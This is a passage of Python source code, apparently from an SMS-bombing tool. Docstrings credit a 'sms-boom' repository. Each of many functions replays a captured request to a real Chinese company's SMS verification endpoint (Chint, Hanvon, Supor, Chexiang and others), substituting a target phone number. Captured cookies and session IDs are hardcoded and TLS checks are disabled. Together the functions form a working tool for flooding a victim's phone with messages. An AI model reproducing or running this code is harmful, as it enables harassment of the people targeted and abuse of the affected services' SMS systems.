    headers = {"Host": "taichi.chint.com:6443", "Connection": "keep-alive", "Accept": "application/json, text/plain, */*", "User-Agent": "Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36", "Origin": "https://taichi.chint.com:6443", "X-Requested-With": "cn.appliedata.photovoltaicstar", "Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "cors", "Sec-Fetch-Dest": "empty", "Referer": "https://taichi.chint.com:6443/", "Accept-Encoding": "gzip, deflate", "Accept-Language": "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7", "Cookie": "SECKEY_ABVK=VVSGKLmvLcbiovveJ9cBEVEaTbFWE4Nt06tMnXj4A44%3D; BMAP_SECKEY=5XniJm9NKVcE3AlPchVQ_4WHdwRLs-0Zs-k30OL4AgTYX_dQqBJtKSN7KsXTAqOWygHSCbPIRRoJOkwF-dWfayIQoN8uGaMhn4bkpTVvgIW1A91B59b7RnoehkMX5wVOQnLQdgXTyo63rN8ZuaLssC0cKtf7kyYOjGP2q1cX9i3ObTGrFN0ND88UuBicZpwQ; SESSION=d562e9c7-8383-4aae-b78c-c7884d1d14e4"}
    url = 'https://taichi.chint.com:6443/eam/api-sms-code/sendSms?phone=19900000000'.replace("19900000000", phone)
    payload = None
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://taichi.chint.com:6443/', timeout=(8, 20), verify=False)
            logger.info(f'正泰 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'正泰 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'正泰失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----正泰{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and j.get('success') is True
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'正泰：发送失败 {str(j)[:120]}')
    return None


def ip31061(tab, browser, phone, dry_run=True):
    """IP31061（43.143.148.105:31061）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_152，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"X-Device-Id": "d_mu20qyxp_yb10c0co", "user-agent": "Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)", "Content-Type": "application/json", "Host": "43.143.148.105:31061", "Connection": "Keep-Alive", "Accept-Encoding": "gzip"}
    url = 'http://43.143.148.105:31061/api/auth/sendCode'
    payload = _json.loads("{\"phone\": \"19900000000\", \"scene\": \"register\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://43.143.148.105:31061/', timeout=(8, 20), verify=False)
            logger.info(f'IP31061 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'IP31061 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'IP31061失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----IP31061{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '0'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'IP31061：发送失败 {str(j)[:120]}')
    return None


def tengyueda(tab, browser, phone, dry_run=True):
    """腾跃达（rider.tengyueda.net）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_167，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"User-Agent": "Dart/3.3 (dart:io)", "Accept-Encoding": "gzip", "Content-Type": "application/json", "app_brand": "OnePlus", "app_longitude": "0.0", "app_model": "PJE110", "app_time": "1798252180", "app_release": "16", "app_code": "92", "app_latitude": "0.0", "app_uuid": "TP1A.220905.001", "app_token": "", "app_system": "1"}
    url = 'https://rider.tengyueda.net/rider/login/sms'
    payload = _json.loads("{\"phone\": \"19900000000\", \"pub_device_system\": 1, \"pub_device_model\": \"PJE110\", \"pub_device_release\": \"16\", \"pub_device_brand\": \"OnePlus\", \"pub_device_uuid\": \"TP1A.220905.001\", \"pub_app_code\": 92, \"pub_area_geo\": 0, \"pub_area_name\": \"\", \"pub_city_geo\": 0, \"pub_city_name\": \"\", \"pub_longitude\": 0.0, \"pub_latitude\": 0.0, \"pub_token\": \"\", \"pub_type\": 0, \"type\": 0}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://rider.tengyueda.net/', timeout=(8, 20), verify=False)
            logger.info(f'腾跃达 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'腾跃达 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'腾跃达失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----腾跃达{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('status')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'腾跃达：发送失败 {str(j)[:120]}')
    return None


def jixiang(tab, browser, phone, dry_run=True):
    """吉象教育（api-app.jixiangedus.com）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_172，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"appInfo": "appName=%E6%AD%A3%E5%90%88%E7%9F%A5%E8%A1%8C&bundleId=com.zz.zhenghezx&versionName=1.0.0&versionCode=1&osType=Android&uid=11438&device=iPA2375&osVersion=14", "Content-Type": "application/json;charset=UTF-8", "Host": "api-app.jixiangedus.com", "Connection": "Keep-Alive", "Accept-Encoding": "gzip", "User-Agent": "okhttp/4.11.0"}
    url = 'https://api-app.jixiangedus.com/userApi/app/user/sendVerificationCode'
    payload = _json.loads("{\"mobile\": \"19900000000\", \"nationCode\": \"86\", \"type\": 1}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api-app.jixiangedus.com/', timeout=(8, 20), verify=False)
            logger.info(f'吉象教育 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'吉象教育 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'吉象教育失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----吉象教育{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'吉象教育：发送失败 {str(j)[:120]}')
    return None


def hanvon(tab, browser, phone, dry_run=True):
    """汉王（api.hanvon.com）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_176，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"Content-Type": "application/json", "Host": "api.hanvon.com", "Connection": "Keep-Alive", "Accept-Encoding": "gzip", "User-Agent": "okhttp/3.12.1"}
    url = 'https://api.hanvon.com/aishoot/api/user/getverifycode'
    payload = _json.loads("{\"userName\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.hanvon.com/', timeout=(8, 20), verify=False)
            logger.info(f'汉王 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'汉王 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'汉王失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----汉王{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'汉王：发送失败 {str(j)[:120]}')
    return None


def aww5(tab, browser, phone, dry_run=True):
    """5aww（api.5aww.com）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_184，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"Host": "api.5aww.com", "Connection": "keep-alive", "sec-ch-ua-platform": "\"Windows\"", "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0", "Accept": "*/*", "sec-ch-ua": "\"Chromium\";v=\"154\", \"Microsoft Edge\";v=\"154\", \"Not A(Brand\";v=\"99\"", "Content-Type": "application/json", "sec-ch-ua-mobile": "?0", "Origin": "https://www.5azj.com", "Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "cors", "Sec-Fetch-Dest": "empty", "Referer": "https://www.5azj.com/", "Accept-Encoding": "gzip, deflate, br, zstd", "Accept-Language": "zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6"}
    url = 'https://api.5aww.com/v1/phone/code'
    payload = _json.loads("{\"phone\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.5aww.com/', timeout=(8, 20), verify=False)
            logger.info(f'5aww dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'5aww dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'5aww失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----5aww{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '100200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'5aww：发送失败 {str(j)[:120]}')
    return None


def ip124(tab, browser, phone, dry_run=True):
    """IP124（112.124.44.146）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_186，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"Host": "112.124.44.146", "Connection": "keep-alive", "sec-ch-ua-platform": "\"Windows\"", "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0", "sec-ch-ua": "\"Chromium\";v=\"154\", \"Microsoft Edge\";v=\"154\", \"Not A(Brand\";v=\"99\"", "Content-Type": "application/json", "sec-ch-ua-mobile": "?0", "Accept": "*/*", "Origin": "https://112.124.44.146", "Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "cors", "Sec-Fetch-Dest": "empty", "Referer": "https://112.124.44.146/", "Accept-Encoding": "gzip, deflate, br, zstd", "Accept-Language": "zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6"}
    url = 'https://112.124.44.146/api/login/sms-code'
    payload = _json.loads("{\"phone\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://112.124.44.146/', timeout=(8, 20), verify=False)
            logger.info(f'IP124 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'IP124 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'IP124失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----IP124{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '0'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'IP124：发送失败 {str(j)[:120]}')
    return None


def qlbeoka(tab, browser, phone, dry_run=True):
    """贝奥卡（rdm.qlbeoka.com:10001）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_211，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"source": "1", "channel": "beoka", "versionCode": "115", "versionName": "1.3.99", "latitude": "0.0", "longitude": "0.0", "Content-Type": "application/json; charset=UTF-8", "Host": "rdm.qlbeoka.com:10001", "Connection": "Keep-Alive", "Accept-Encoding": "gzip", "User-Agent": "okhttp/5.0.0-alpha.2"}
    url = 'http://rdm.qlbeoka.com:10001/auth/user/phoneCode'
    payload = _json.loads("{\"phone\": \"19900000000\", \"type\": 2}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://rdm.qlbeoka.com:10001/', timeout=(8, 20), verify=False)
            logger.info(f'贝奥卡 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'贝奥卡 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'贝奥卡失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----贝奥卡{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'贝奥卡：发送失败 {str(j)[:120]}')
    return None


def qibing(tab, browser, phone, dry_run=True):
    """骑兵到家（mallapipreview.qibingdaojia.com）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_060，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"User-Agent": "Android;PJE110_16.0.3.500(CN01);OnePlus;PJE110;1080*2208;version:8.64.0", "Connection": "Keep-Alive", "Accept-Encoding": "gzip", "Content-Type": "application/json;charset=utf-8", "X-CLIENT-ID": "Android_SJ", "X-TIMESTAMP": "1781951230534", "X-APP-VERSION": "8.64.0"}
    url = 'https://mallapipreview.qibingdaojia.com/smsSendService/sendSmsCaptcha'
    payload = _json.loads("{\"templateCode\": \"SMS_200181176\", \"signName\": \"奇兵到家\"}".replace("19900000000", phone))
    qparams = _json.loads("{\"phoneNumber\": \"19900000000\"}".replace("19900000000", phone))

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://mallapipreview.qibingdaojia.com/', timeout=(8, 20), verify=False)
            logger.info(f'骑兵到家 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'骑兵到家 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'骑兵到家失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----骑兵到家{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '0' and j.get('payload') is True
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'骑兵到家：发送失败 {str(j)[:120]}')
    return None


def supor(tab, browser, phone, dry_run=True):
    """苏泊尔（iot-app.supor.com）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_064，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"User-Agent": "okhttp/3.14.9", "Connection": "Keep-Alive", "Accept-Encoding": "gzip", "token-header": "Authorization", "Authorization": "Bearer", "uniqueId": "ANDROID-ffffffff-ab86-9c00-ffff-ffffab869c00", "appVersion": "3.6.2", "source": "ANDROID", "lat": "", "lon": "", "Content-Type": "application/json; charset=UTF-8"}
    url = 'https://iot-app.supor.com/iot/app/v1/user/sendSmsCode'
    payload = _json.loads("{\"areaCode\": \"+86\", \"mobile\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://iot-app.supor.com/', timeout=(8, 20), verify=False)
            logger.info(f'苏泊尔 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'苏泊尔 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'苏泊尔失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----苏泊尔{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '0'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'苏泊尔：发送失败 {str(j)[:120]}')
    return None


def chexiang(tab, browser, phone, dry_run=True):
    """车享家（cxjapp.chexiang.com）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_066，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"User-Agent": "{\"appCode\":\"MongoToC\",\"appVersion\":\"9.1.6\",\"clientId\":\"188957061e2847379d63f33c87b77bd5\",\"deviceId\":\"ffffffff-eedc-d96b-0000-00005d7efd3d\",\"deviceManufacturer\":\"OnePlus\",\"origin\":\"Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36\",\"plateformType\":\"android\",\"signVersion\":\"0.2\",\"signature\":\"\",\"sourceCode\":\"CXB0017\",\"userToken\":\"\"}", "Accept-Encoding": "gzip, deflate, br, zstd", "Content-Type": "application/json", "sec-ch-ua-platform": "\"Android\"", "saikemobilehead": "{\"deviceId\":\"ffffffff-eedc-d96b-0000-00005d7efd3d\",\"appVersion\":\"9.1.6\",\"plateformType\":\"android\",\"clientId\":\"188957061e2847379d63f33c87b77bd5\",\"sourceCode\":\"CXB0017\",\"appCode\":\"MongoToC\",\"deviceManufacturer\":\"OnePlus\",\"userToken\":\"\"}", "sec-ch-ua": "\"Not)A;Brand\";v=\"8\", \"Chromium\";v=\"138\", \"Android WebView\";v=\"138\"", "sec-ch-ua-mobile": "?1", "Origin": "https://cxjapp.chexiang.com", "X-Requested-With": "com.saike.android.mongo", "Sec-Fetch-Site": "same-origin", "Sec-Fetch-Mode": "cors", "Sec-Fetch-Dest": "empty", "Referer": "https://cxjapp.chexiang.com/cx/cxj/web/pages/login/mslogin?backUrl=%2Fpages%2Fmember%2Findex", "Accept-Language": "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7", "Cookie": "user_trace_cookie=CiA9E2o7YyOSRBPRxl7rAg==; sl-session=9dfiH6O0PGrTanV2ZAXw/Q==; scookie0=4f50b52591354591bd44352885316c05; scookie1=1782276900498; cxjapp_platform_data=%7B%22uuid%22%3A%224AC7A652-6614-4D0E-94A6-2430B3BBD580%22%2C%22version%22%3A%22H5_6.7.5%22%2C%22cityName%22%3A%22%u4E0A%u6D77%u5E02%22%2C%22cityCode%22%3A%22310100%22%2C%22userId%22%3A%22%22%2C%22mobile%22%3A%22%22%7D; scookie2=1782276900938"}
    url = 'https://cxjapp.chexiang.com/service/app/user/getSmsCode'
    payload = _json.loads("{\"accountName\": \"19900000000\", \"useType\": 3, \"appCode\": \"MongoToC\", \"accountType\": \"2\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://cxjapp.chexiang.com/', timeout=(8, 20), verify=False)
            logger.info(f'车享家 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'车享家 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'车享家失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----车享家{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('errorCode')) == '0'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'车享家：发送失败 {str(j)[:120]}')
    return None


def lawhelp(tab, browser, phone, dry_run=True):
    """365法帮（apponline.365lawhelp.com）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_079，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"User-Agent": "okhttp/4.12.0", "Accept-Encoding": "gzip", "version_number": "8.1.3", "androidversion": "16", "devicebrand": "OnePlus:PJE110", "edition": "8.1.3", "system": "android", "source": "oppo", "sign": "05A98B7A50AB48B0C197555AF010334B", "timestamp": "1782999068", "Cookie": "PHPSESSID=95bdc4103b97786ce9d617a5bf658fd2"}
    url = 'https://apponline.365lawhelp.com/index.php/common/sendSms'
    payload = _json.loads("{\"phone\": \"19900000000\", \"type\": \"checkregister\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://apponline.365lawhelp.com/', timeout=(8, 20), verify=False)
            logger.info(f'365法帮 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'365法帮 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'365法帮失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----365法帮{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('status')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'365法帮：发送失败 {str(j)[:120]}')
    return None


def jiuchao(tab, browser, phone, dry_run=True):
    """九潮（www.jiuchao.net:48080）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_083，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"Accept": "*/*", "terminal": "32", "tenant-id": "1", "user-agent": "Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0", "Content-Type": "application/json;charset=UTF-8", "Host": "www.jiuchao.net:48080", "Connection": "Keep-Alive", "Accept-Encoding": "gzip"}
    url = 'https://www.jiuchao.net:48080/app-api/member/auth/send-sms-code'
    payload = _json.loads("{\"mobile\": \"19900000000\", \"scene\": 1}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.jiuchao.net:48080/', timeout=(8, 20), verify=False)
            logger.info(f'九潮 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'九潮 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'九潮失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----九潮{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '1004023004'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'九潮：发送失败 {str(j)[:120]}')
    return None


def eyes(tab, browser, phone, dry_run=True):
    """慧眼（api.ingeniouseyes.com）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_090，纯 HTTP GET、无图形码。
    """
    import json as _json

    import requests

    headers = {"Content-Type": "application/json", "token": "", "device": "Android_Cabinet", "Accept-Language": "zh_CN", "Host": "api.ingeniouseyes.com", "Connection": "Keep-Alive", "Accept-Encoding": "gzip", "User-Agent": "okhttp/3.14.9"}
    url = 'http://api.ingeniouseyes.com/ineyes-api/api/common/sendVerifyCode?phone=19900000000'.replace("19900000000", phone)
    payload = None
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.ingeniouseyes.com/', timeout=(8, 20), verify=False)
            logger.info(f'慧眼 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'慧眼 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('GET', url, params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'慧眼失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----慧眼{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '0'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'慧眼：发送失败 {str(j)[:120]}')
    return None


def weiyu(tab, browser, phone, dry_run=True):
    """济南微雨（s8wy6.jinanweiyu.top）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_235，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"User-Agent": "Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36", "Connection": "Keep-Alive", "Charset": "UTF-8", "Accept-Encoding": "gzip", "Accept": "*/*", "Content-Type": "application/x-www-form-urlencoded", "Host": "s8wy6.jinanweiyu.top"}
    url = 'https://s8wy6.jinanweiyu.top/api/code/sms'
    payload = _json.loads("{\"deviceId\": \"07db0aef57d4455eacf056afc01a7dd7\", \"phone\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://s8wy6.jinanweiyu.top/', timeout=(8, 20), verify=False)
            logger.info(f'济南微雨 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'济南微雨 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', url, params=qparams, data=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'济南微雨失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----济南微雨{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'济南微雨：发送失败 {str(j)[:120]}')
    return None


def gexing(tab, browser, phone, dry_run=True):
    """格行（gxsjl.ge-xing.cn:32004）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_237，纯 HTTP GET、无图形码。
    """
    import json as _json

    import requests

    headers = {"accessToken": "", "Host": "gxsjl.ge-xing.cn:32004", "Connection": "Keep-Alive", "Accept-Encoding": "gzip", "User-Agent": "okhttp/3.12.0"}
    url = 'http://gxsjl.ge-xing.cn:32004/api/v1/video/sendMessageCode'
    payload = None
    qparams = _json.loads("{\"phone\": \"19900000000\"}".replace("19900000000", phone))

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://gxsjl.ge-xing.cn:32004/', timeout=(8, 20), verify=False)
            logger.info(f'格行 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'格行 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('GET', url, params=qparams, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'格行失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----格行{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'格行：发送失败 {str(j)[:120]}')
    return None


def yuanjiao(tab, browser, phone, dry_run=True):
    """环源交（mall.hbyuanjiao.cn）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_238，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

